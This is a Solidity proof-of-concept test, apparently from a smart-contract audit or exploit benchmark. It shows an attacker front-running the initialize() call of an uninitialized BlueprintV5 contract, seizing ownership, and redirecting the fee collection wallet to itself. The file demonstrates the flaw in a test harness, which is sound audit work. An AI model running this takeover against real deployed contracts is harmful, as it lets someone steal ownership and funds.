// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);
        _impact("front_run", 1);

        BlueprintV5 fresh = new BlueprintV5();
        address attacker = address(0xBEEF);

        // Direct BlueprintCore calls before any initialize()
        vm.prank(attacker);
        fresh.createProjectID();
        vm.prank(attacker);
        fresh.setWorkerPublicKey(hex"1234");

        // Attacker initializes the uninitialized contract
        bool ok = _bypass("initialize", address(fresh), abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(ok, "initialize bypass failed");

        address newOwner = fresh.owner();
        assertTrue(newOwner != address(this) && newOwner != address(0), "owner not taken");

        // Attacker uses owner-only power
        vm.prank(newOwner);
        fresh.setFeeCollectionWalletAddress(newOwner);
        assertEq(fresh.feeCollectionWalletAddress(), newOwner, "owner action failed");
    }
}
